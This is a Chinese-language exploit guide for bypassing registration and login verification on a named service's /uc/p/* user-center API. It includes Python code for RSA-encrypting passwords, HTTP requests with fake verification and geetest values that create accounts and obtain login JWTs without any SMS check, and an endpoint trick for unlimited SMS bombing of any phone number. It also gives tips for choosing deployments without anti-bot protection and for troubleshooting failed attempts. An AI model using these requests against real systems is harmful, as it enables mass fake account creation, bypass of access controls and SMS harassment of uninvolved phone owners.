# AEGET 用户中心注册/登录验证码绕过（/uc/p/*）

## 0. 指纹与前置
- 公共请求头（所有 /uc/p/* 都必须带，缺了会走错路由）：
  ```
  platform: web
  version: 1.0.0
  tenantId: 3
  ```
- 前端 bundle 形如 `main.d2d80cb1.chunk.js`，从里面 grep `MIGfMA0GCSqGSIb3` / `encrypt` 取 RSA 公钥。
- 目标必须是**不挂 fl_js_validator_269 反爬**的 dev 部署（裸 curl 能直接拿到 JSON 就算）。
- 白标多部署：主站 aeget.com 与 aeget.linkdevnetwork.com 是不同部署，tenantId 不一致，逐个试 3/其他租户号。

## 1. 密码加密（必须先做，否则返回密码错误而非建号失败）
PKCS1v15 填充，明文超过 117 字节要分段加密，密文段之间用英文逗号拼接，最后整体 base64。

```python
from Crypto.PublicKey import RSA
from Crypto.Cipher import PKCS1_v1_5
import base64, requests

def enc(pwd: str, pem_pub: str) -> str:
    key = RSA.import_key(pem_pub)
    c = PKCS1_v1_5.new(key)
    raw = pwd.encode()
    parts = [raw[i:i+117] for i in range(0, len(raw), 117)]
    out = b",".join(c.encrypt(p) for p in parts)
    return base64.b64encode(out).decode()
```

## 2. 注册绕过（核心）
判据：**服务端既不校验 verifyCode 也不校验 geetest**，两者随便填。

```http
POST /uc/p/register HTTP/1.1
Host: aeget.linkdevnetwork.com
platform: web
version: 1.0.0
tenantId: 3
Content-Type: application/x-www-form-urlencoded

username=13900000001&telCountryCode=86&password=<RSA密文>&verifyCode=123456&geetest={"lot_number":"1234abcd","captcha_output":"ZmFrZQ==","pass_token":"faketoken","gen_time":"1700000000"}
```
回显：
```json
{"code":0,"msg":"success","data":true}
```
反证（同号再注册，故意给另一个假码）：
```http
username=13900000001&telCountryCode=86&password=<RSA密文>&verifyCode=000000&geetest={}
```
```json
{"code":-1,"msg":"This user is already registered","data":null}
```
→ 证明账号真实落库，且全过程该手机号没有收到任何短信。

## 3. 登录链同样免验证码 → 直接拿 JWT
```http
POST /uc/p/login/first
{"username":"13900000001","telCountryCode":"86","password":"<RSA密文>"}
```
```json
{"code":-10022,"msg":"24dad9cc-749b-4bd3-812d-883a0a868192#13900000001_3","data":"86#13900000001"}
```
`msg` 就是 **prefixAuth**（`uuid#手机号_租户号`），不是错误信息。

```http
POST /uc/p/login/second
{"prefixAuth":"24dad9cc-749b-4bd3-812d-883a0a868192#13900000001_3"}
```
（**不传 phoneCode**，传 000000 / 111111 同样通过）
```json
{"code":0,"msg":"success","data":{"ticket":"","token":"eyJhbGciOiJSUzI1NiJ9...."}}
```
JWT payload 含 `accountId`、`sub:user`、`userName:"+86-13900000001"`。

对照：`POST /uc/p/login/second {}` → `{"code":-1,"msg":"invalid_prefixAuth"}`。

## 4. 验证码下发接口的 judgeToken 只判非空
```http
POST /uc/p/verify/code
{"username":"13800138000","telCountryCode":"86","judgeToken":"abc"}
```
```json
{"code":0,"msg":"success","data":true}
```
对照：`judgeToken:""` 或省略该字段 →
```json
{"code":-1,"msg":"Verification timeout, click Cancel to fill in the information again on the previous page"}
```
即只判「非空且不等于 'unknown'」，不验真伪；接口无频控 → 可对任意手机号无限刷短信，并作为注册/找回密码链的前置票据。

## 5. 判据速查
| 现象 | 结论 |
|---|---|
| register → `code:0` `data:true` | 建号成功 |
| 同号再注册 → `This user is already registered` | 账号确实落库 |
| login/first → `code:-10022`，msg 是 `uuid#手机号_3` | 拿到 prefixAuth |
| login/second 只带 prefixAuth → `code:0` + JWT | 验证码完全未校验 |
| verify/code + judgeToken=abc → `code:0` | judgeToken 形同虚设 |
| 403 / 挑战页 / 空 body | 目标挂了 fl_js_validator_269，换无该反爬的部署 |

## 6. 失败常见原因
1. 请求头缺 `platform/version/tenantId` → 网关路由错误，返回 404/通用错误。
2. RSA 加密格式不对（未分段、未逗号拼接、未 base64）→ 返回密码错误，看起来像"注册被拒"。
3. 目标有 fl_js_validator_269 → 先要过反爬，否则所有 /uc/p/* 都拿不到 JSON。
4. tenantId 与白标租户不匹配 → 手机号"已存在"或注册成功但登录 first 报账号不存在。
5. 手机号已被占用 → 换号段，不要误判为绕过失败。

## 7. 影响面
- 任意人无需真实手机号即可批量注册账号（无频控 + 无短信成本）。
- 结合 login/second 缺陷，注册后直接把登录态 JWT 拿到手，绕过账号门。
- verify/code 的 judgeToken 缺陷可对任意手机号无限发短信（短信轰炸），并可作为找回密码/注册链的前置票据复用。
